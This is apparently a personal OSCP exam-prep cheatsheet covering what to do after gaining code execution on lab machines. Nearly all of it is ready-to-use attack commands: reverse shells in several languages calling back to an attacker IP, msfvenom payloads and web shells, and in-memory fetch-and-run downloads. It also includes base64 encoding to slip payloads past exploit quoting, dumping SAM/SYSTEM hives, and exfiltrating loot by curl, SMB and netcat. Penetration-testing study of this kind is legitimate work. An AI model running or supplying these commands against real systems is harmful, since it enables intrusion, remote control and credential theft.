---
tags:
  - oscp
  - cheatsheet
  - shells
  - file-transfer
  - windows
  - linux
aliases:
  - Shells Cheatsheet
  - File Transfer Cheatsheet
  - Reverse Shells
  - OSCP Commands
created: 2026-11-30
---

# Shells, File Transfer & Command Cheatsheet

> [!abstract] How to use this note
> This is the **"I have code execution, now what?"** reference — getting a shell, upgrading it, moving files on/off the box, and the handful of built-in commands you run on every host.
> Everything is split by **environment**: `cmd`, PowerShell, or Linux — because the exact same task needs a different command in each. Match the box you're on to the right block.
> For the full **Active Directory** attack flow (enumeration, roasting, BloodHound, lateral movement, DCSync), see [[Active Directory Playbook]]. This note is the plumbing *underneath* that.

> [!tip] Variables to set on Kali
> ```bash
> :: Kali IP
> export LHOST=10.10.14.x
>
> :: Listener Port
> export LPORT=4444
>
> :: Attack Target IP
> export TARGET=10.10.x.x
> ```

---

## 1. Listeners

Basic netcat listener

```bash
nc -lvnp 4444
```

rlwrap (Windows) - Includes features such as command history

``` bash
rlwrap nc -lvnp 4444
```

pwncat-cs (Linux) - Upgrades to a full TTY automatically

``` bash
pwncat-cs -lp 4444
```

Metasploit multi/handler (Meterpreter Shell)

``` bash
sudo msfconsole -q -x "use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST $LHOST; set LPORT $LPORT; run"
```

---

## 2. Reverse Shells

### 2a. Linux Target

```bash
:: Bash Shell
bash -i >& /dev/tcp/10.10.14.x/4444 0>&1

:: Bash -c wrapper — use when the injection point needs bash invoked explicitly
bash -c 'bash -i >& /dev/tcp/10.10.14.x/4444 0>&1'

:: Bash alternate — when the above gets mangled by the shell/webapp
/bin/bash -l > /dev/tcp/10.10.14.x/4444 0<&1 2>&1

:: sh fallback — when bash isn't present
sh -i >& /dev/tcp/10.10.14.x/4444 0>&1

:: mkfifo — most reliable when redirection gets stripped
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.x 4444 >/tmp/f

:: Python3 one-liner
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.14.x",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/bash","-i"])'

:: Netcat with -e (only if this build supports it)
nc 10.10.14.x 4444 -e /bin/bash

:: Perl
perl -e 'use Socket;$i="10.10.14.x";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```

### 2b. Windows target (PowerShell))

```powershell
:: PowerShell reverse shell one-liner (the Nishang-style workhorse) — paste into a PS prompt or run via payload
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.x',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

:: Powercat — download into memory and fire reverse shell (host powercat.ps1 on your HTTP server first)
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/powercat.ps1');powercat -c 10.10.14.x -p 4444 -e powershell"

:: ConPtyShell — gives a FULLY interactive PTY on Windows (tab-complete, arrows). Start 'stty raw -echo; nc -lvnp 4444' on Kali first
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/Invoke-ConPtyShell.ps1');Invoke-ConPtyShell 10.10.14.x 4444"
```

### 2c. Windows target (cmd / nc.exe)
```batch
:: Upload nc.exe to the target first, then call back with a cmd shell
nc.exe 10.10.14.x 4444 -e cmd.exe
```

### 2d. msfvenom — generate payloads when you need a file/binary
```bash
:: Windows x64 staged (needs multi/handler) — EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o shell.exe

:: Windows x64 STAGELESS raw shell (plain nc listener catches it) — more reliable, no MSF needed
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o shell.exe

:: Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o shell.elf

:: Windows DLL (for DLL hijacking / rundll32)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f dll -o evil.dll

:: ASPX web shell (upload to an IIS upload point)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f aspx -o shell.aspx

:: WAR for Tomcat manager
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o shell.war
```

---

## 3. Modifying exploits — quotes, spaces & executing payloads

> [!abstract] The problem in one sentence
> Public exploits (exploit-db, GitHub) have a spot where *they* run a command — usually something like `exec("whoami")`. When you swap in your own reverse shell, it breaks, because your command's **quotes** collide with the exploit's quotes. This section is how to win that fight every time.

### 3a. See the layers (why it breaks)
Your command sits *inside* the exploit's own quoting. Take a typical injection point:

```
exec("whoami")
```

That `whoami` lives inside **double quotes**. If the exploit line is itself inside a string (very common — e.g. an SQL `'...'` wrapper, or a Python `"..."`), there's a **second** layer around it. So your command has to survive being parsed by *every* layer without ending a string early.

> [!danger] The two collisions
> - Your command contains a **double quote** `"` → it closes the exploit's `exec("...")` early. Everything after becomes garbage.
> - Your command contains a **single quote** `'` → it closes an outer SQL/script `'...'` layer early.
>
> A raw PowerShell or `bash -c '...'` reverse shell is full of both, so pasting it in **cannot** work. It's not you doing it wrong — the command literally can't sit inside those quotes unescaped.

### 3b. Spaces — mostly harmless, don't panic
Many `exec()` calls split the string on whitespace into *program + arguments*:

```
exec("powershell -enc AAAA")   ->   [ powershell , -enc , AAAA ]
```

So **spaces between arguments are fine and necessary** — they *are* the separators. A space only hurts when it's *inside one argument*, like a path `C:\Program Files\x.exe`, which gets split in the wrong place. For normal commands you won't hit this. Stop fearing spaces; fear the quotes.

> [!note] One related gotcha — backslashes
> Inside a script string (Java/Python/JS), `\` is an escape character, so Windows paths like `C:\Windows\Temp` may need doubling to `C:\\Windows\\Temp`. Yet another reason to avoid typing paths into the injection point.

### 3c. The escape hatch that kills quotes AND spaces — base64
Base64's whole alphabet is `A-Z a-z 0-9 + / =` — **no quotes, no single quotes, no backslashes.** So an encoded command sails through every quoting layer untouched. Write your messy command once, encode it, paste the boring blob.

```bash
:: The reverse shell you actually want (short + clear)
bash -i >& /dev/tcp/10.10.14.x/4444 0>&1

:: Encode it — the output has no quotes/spaces/redirects to break the exploit
echo -n 'bash -i >& /dev/tcp/10.10.14.x/4444 0>&1' | base64 -w0
:: -> e.g. YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC54LzQ0NDQgMD4mMQ==

:: What you drop into the exploit's command slot (decode on the target, pipe to bash)
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC54LzQ0NDQgMD4mMQ== | base64 -d | bash
```

```powershell
:: Windows equivalent — encode a PS payload as UTF-16LE base64, run with -enc

echo -n '<your PS one-liner>' | iconv -t UTF-16LE | base64 -w0

powershell -enc <BASE64>
```
> [!important] Use Cyberchef to help encode payloads. For windows, Use:
> 1. UTF-16LE (1200)
> 2. Encode to Base64

> [!tip] Why `powershell -enc` is the exam favourite
> It's **self-contained** — one program, one flag, one base64 argument, no pipes or redirects. That means it drops cleanly into even a bare `exec("...")` that doesn't invoke a shell. The `echo <b64> | base64 -d | bash` form needs a real shell (pipes), so for a bare non-shell `exec()` on Linux you may still need a `bash -c "..."` wrapper around it.

### 3d. If you can't encode — escape per layer, or stage a file
If PowerShell/base64 isn't available, you escape **one layer at a time**:

```
:: A double quote that must reach the inner program -> escape it for the script layer
\"

:: A single quote that must survive an SQL '...' wrapper -> SQL doubles it
''

:: A literal backslash inside a script string
\\
```

Fiddly and error-prone under pressure — so prefer this instead: make the exploit run ONE trivial, quote-free command that pulls your payload and runs it (download via §6), and keep the real reverse shell inside that file.

### 3e. Executing a file / command on the target
Once a binary or script is on the box, here's how you actually run it in each environment.

```batch
:: cmd — run an exe (current dir needs no prefix, but be explicit)
program.exe

:: cmd — full path / force via cmd
cmd /c C:\Windows\Temp\program.exe

:: cmd — launch detached (useful for GUI / non-blocking)
start C:\Windows\Temp\program.exe

:: cmd — run a batch script
script.bat
```

```powershell
:: PowerShell — run an exe in the CURRENT dir (the .\ is mandatory)
.\program.exe

:: PowerShell — run via call operator (needed when the path is in a variable or has spaces)
& "C:\Program Files\tool\program.exe"

:: PowerShell — launch a process
Start-Process C:\Windows\Temp\program.exe

:: PowerShell — run a .ps1 despite execution policy
powershell -ep bypass -f .\script.ps1

:: PowerShell — run a script's functions in memory (fileless), then call one
IEX(Get-Content .\script.ps1 -Raw)
```

```bash
:: Linux — run a binary (must be executable first)
chmod +x ./binary
./binary

:: Linux — run by interpreter (no +x needed)
bash script.sh
python3 script.py

:: Linux — source into the current shell (keeps env/vars/functions)
source ./script.sh
```

---

## 4. Upgrade a dumb shell to a real TTY

> [!tip] Do this the moment you land — a dumb shell has no tab-complete, no Ctrl-C, no `su`/`ssh`
> ```bash
> :: Step 1 — on the Linux target, spawn a PTY (try these in order of preference)
> python3 -c 'import pty;pty.spawn("/bin/bash")'
>
> :: If Python is not installed
> script -qc /bin/bash /dev/null
>
> :: Step 2 — background the shell with Ctrl-Z, then on Kali fix the terminal
> stty raw -echo; fg
>
> :: Step 3 — back in the shell, set term type and size (get rows/cols from 'stty size' in another Kali tab)
> export TERM=xterm
> stty rows 38 columns 116
> ```

---

## 5. File transfer — hosting a server on Kali

> [!note] Pick the protocol the target can reach
> HTTP works almost everywhere. SMB is gold on Windows (no download tool needed — it's built into the OS). Fall back to FTP/nc when egress is weird.

```bash
:: HTTP server
python3 -m http.server 80

:: HTTPS server if the target only allows 443 / inspects traffic
python3 -m http.server 443

:: uploadserver (send files to /upload)
python3 -m uploadserver 8000

:: updog — alternative HTTP server with a browser upload form
updog -p 80

:: Impacket SMB server — Windows can copy straight from \\KALI\share with no download tool
impacket-smbserver share . -smb2support

:: SMB server WITH auth (newer Windows refuses anonymous SMB — use creds)
impacket-smbserver share . -smb2support -user kali -password kali

:: FTP server
python3 -m pyftpdlib -p 21 -w
```

---

## 6. Download FROM Kali → onto the target

### 6a. Windows — PowerShell
```powershell
:: Invoke-WebRequest (iwr/wget)
iwr -Uri http://10.10.14.x/winPEAS.exe -OutFile C:\Windows\Temp\winPEAS.exe

:: WebClient DownloadFile (if iwr is missing)
(New-Object Net.WebClient).DownloadFile('http://10.10.14.x/nc.exe','C:\Windows\Temp\nc.exe')

:: FILELESS — download a script straight into memory and run it (no file on disk = less AV noise)
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/PowerView.ps1')

:: Pull a file directly off your SMB share (no download util needed)
copy \\10.10.14.x\share\winPEAS.exe C:\Windows\Temp\winPEAS.exe
```

### 6b. Windows — cmd / living-off-the-land
```batch
:: certutil
certutil -urlcache -split -f http://10.10.14.x/nc.exe C:\Windows\Temp\nc.exe

:: bitsadmin (if certutil is missing)
bitsadmin /transfer job /download /priority normal http://10.10.14.x/nc.exe C:\Windows\Temp\nc.exe

:: Copy off an SMB share
copy \\10.10.14.x\share\nc.exe C:\Windows\Temp\nc.exe
```

### 6c. Linux target
```bash
:: wget
wget http://10.10.14.x/linpeas.sh -O /tmp/linpeas.sh

:: curl
curl http://10.10.14.x/linpeas.sh -o /tmp/linpeas.sh

:: Fileless — pipe a script straight into a shell
curl http://10.10.14.x/linpeas.sh | bash

:: /dev/tcp download  (if wget AND curl are both missing)
exec 3<>/dev/tcp/10.10.14.x/80; echo -e "GET /linpeas.sh HTTP/1.1\nHost: 10.10.14.x\n\n" >&3; cat <&3
```

### 6d. No network path at all? Paste it as base64
```bash
:: 1. Encode file into a single string in Kali
base64 -w0 shell.exe ; echo
```
```powershell
:: Windows - Decode on windows to get the file back
[IO.File]::WriteAllBytes("C:\Windows\Temp\shell.exe",[Convert]::FromBase64String("<PASTE_BASE64>"))
```
```bash
:: Linux - Decode on windows to get the file back
echo "<PASTE_BASE64>" | base64 -d > /tmp/shell.elf
```

---

## 7. Upload FROM the target → back to Kali (exfil / loot)

> [!important] You'll need this for pulling hashes, config files, SAM/SYSTEM hives, keepass DBs, etc.

### 7a. Windows → Kali
```powershell
:: Easiest — copy the loot onto your SMB share (start 'impacket-smbserver share .' on Kali)
copy C:\loot\SAM \\10.10.14.x\share\SAM

:: Older box with no curl.exe — WebClient POST (field name differs, so fall back to curl/SMB if this 400s)
(New-Object Net.WebClient).UploadFile('http://10.10.14.x:8000/upload','C:\loot\hashes.txt')

:: WebClient - POST the file to /upload on Python uploadserver
(New-Object Net.WebClient).UploadFile('http://10.10.14.x:8000/upload','C:\loot\hashes.txt')

:: Curl - POST the file to /upload on Python uploadserver
curl.exe -X POST http://10.10.14.x:8000/upload -F "files=@C:\loot\hashes.txt"

:: Encode the file to base64 and decode on Kali
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\loot\flag.txt"))
```

### 7b. Linux → Kali
```bash
:: scp (if you have SSH creds on either side)
scp /tmp/loot.tar kali@10.10.14.x:/home/kali/

:: POST the file to /upload on Python uploadserver
curl -X POST http://10.10.14.x:8000/upload -F "files=@/tmp/loot.tar"

:: netcat push — start 'nc -lvnp 4444 > loot.tar' on Kali FIRST
nc 10.10.14.x 4444 < /tmp/loot.tar
```

> [!tip] Catching files with netcat on Kali
> ```bash
> :: Receiver side — write whatever comes in to a file
> nc -lvnp 4444 > loot.tar
> ```

---

## 8. Dumping credential stores to pull back to Kali

> [!note] On Windows you usually can't read the live SAM — save the hives, then crack offline on Kali
> ```batch
> :: Save the registry hives (needs admin) — then exfil all three via §7
> reg save HKLM\SAM C:\Windows\Temp\SAM
> reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
> reg save HKLM\SECURITY C:\Windows\Temp\SECURITY
> ```
> ```bash
> :: On Kali — extract the hashes from the saved hives
> impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
> ```

---

## 9. On-host enumeration — run these the second you get a shell

> [!warning] `whoami` / `net` / `systeminfo` "not recognised"? Your PATH is broken
> Restricted shells (webshells, some service shells) land with an empty or partial PATH, so the built-in tools can't be found even though they exist. Repair PATH before you enumerate:
> ```powershell
> :: PowerShell — repopulate PATH with the standard Windows locations
> $env:Path += ';C:\Windows\System32;C:\Windows;C:\Windows\System32\Wbem;C:\Windows\System32\WindowsPowerShell\v1.0'
> ```
> ```batch
> :: cmd — same idea
> set PATH=%PATH%;C:\Windows\System32;C:\Windows;C:\Windows\System32\Wbem
> ```
> Or skip PATH entirely and call the tool by its full path, e.g. `C:\Windows\System32\whoami.exe /priv`.

### 9a. Windows (works in both cmd and PowerShell)
```batch
:: Who am I, and what privileges do I hold (SeImpersonate here = Potato privesc)
whoami /all
whoami /priv
whoami /groups

:: Local users and local admins
net user
net localgroup administrators

:: System info — OS build/patch level for kernel-exploit matching
systeminfo

:: Network — interfaces, routes, listening ports, ARP neighbours
ipconfig /all
route print
netstat -ano
arp -a

:: What's running / what's scheduled (service & task abuse)
tasklist /svc
schtasks /query /fo LIST /v

:: Hunt for passwords left in files
findstr /si password *.txt *.ini *.config *.xml
```

### 9b. Windows — domain context (cmd)
```batch
:: Domain users / groups / admins — pulled from the DC
net user /domain
net group "Domain Admins" /domain
net group "Enterprise Admins" /domain

:: Where the domain controllers live
nltest /dclist:corp.com
```

> [!info] Deeper AD enumeration from the host uses PowerView / SharpHound
> Download `PowerView.ps1` fileless (§6a) then `Get-NetUser`, `Get-NetGroup`, `Find-LocalAdminAccess`. For the full remote-from-Kali flow (BloodHound, Kerberoast, spraying, lateral movement, DCSync) see [[Active Directory Playbook]].

### 9c. Linux
```bash
:: Identity and sudo rights — 'sudo -l' is the single highest-value privesc check
id
sudo -l

:: SUID binaries — cross-check hits against GTFOBins
find / -perm -4000 -type f 2>/dev/null

:: Cron jobs you might hijack
cat /etc/crontab
ls -la /etc/cron.*

:: Kernel / distro version for exploit matching
uname -a
cat /etc/os-release

:: Readable sensitive files
cat /etc/passwd
ls -la /home/*/.ssh/ 2>/dev/null
```

---

## 10. Automated privesc enumerators (download via §6, run, exfil output via §7)

```bash
:: Windows — pick one
winPEASx64.exe
.\PrivescCheck.ps1     # lighter, PowerShell-native
.\Seatbelt.exe -group=all

:: Linux
./linpeas.sh
./linenum.sh
```

> [!warning] AMSI may block PowerShell scripts/downloads
> If `IEX(...DownloadString...)` or a `.ps1` dies with a "malicious content" error, that's AMSI. Options: write the file to disk with `certutil` instead, run the compiled `.exe` version, or apply an AMSI bypass before loading the script. Don't burn time fighting it — swap to the EXE.

---

# ──────────  QUICK REFERENCE  ──────────

> [!quote] The commands you'll actually type most

```bash
:: 1. Listener
rlwrap nc -lvnp 4444

:: 2. Linux reverse shell
bash -i >& /dev/tcp/10.10.14.x/4444 0>&1

:: 3. Encode a command to dodge exploit quotes/spaces
echo -n 'bash -i >& /dev/tcp/10.10.14.x/4444 0>&1' | base64 -w0

:: 4. TTY upgrade (then Ctrl-Z, 'stty raw -echo; fg')
python3 -c 'import pty;pty.spawn("/bin/bash")'

:: 5. Host files over HTTP
python3 -m http.server 80

:: 6. Host files over SMB (for Windows)
impacket-smbserver share . -smb2support

:: 7. Windows download (cmd/LOLBin)
certutil -urlcache -f http://10.10.14.x/nc.exe C:\Windows\Temp\nc.exe

:: 8. Windows download (PowerShell)
iwr http://10.10.14.x/winPEAS.exe -OutFile C:\Windows\Temp\wp.exe

:: 9. Linux download
wget http://10.10.14.x/linpeas.sh -O /tmp/lp.sh

:: 10. Windows privilege check (SeImpersonate = Potato)
whoami /priv

:: 11. Linux privilege check (always run this)
sudo -l
```

---

### Related notes
- [[Active Directory Playbook]]
- [[OSCP Toolkit and Web Server Checklist]]
- [[OSCP Preperation]]
- [[Notes Creation]]
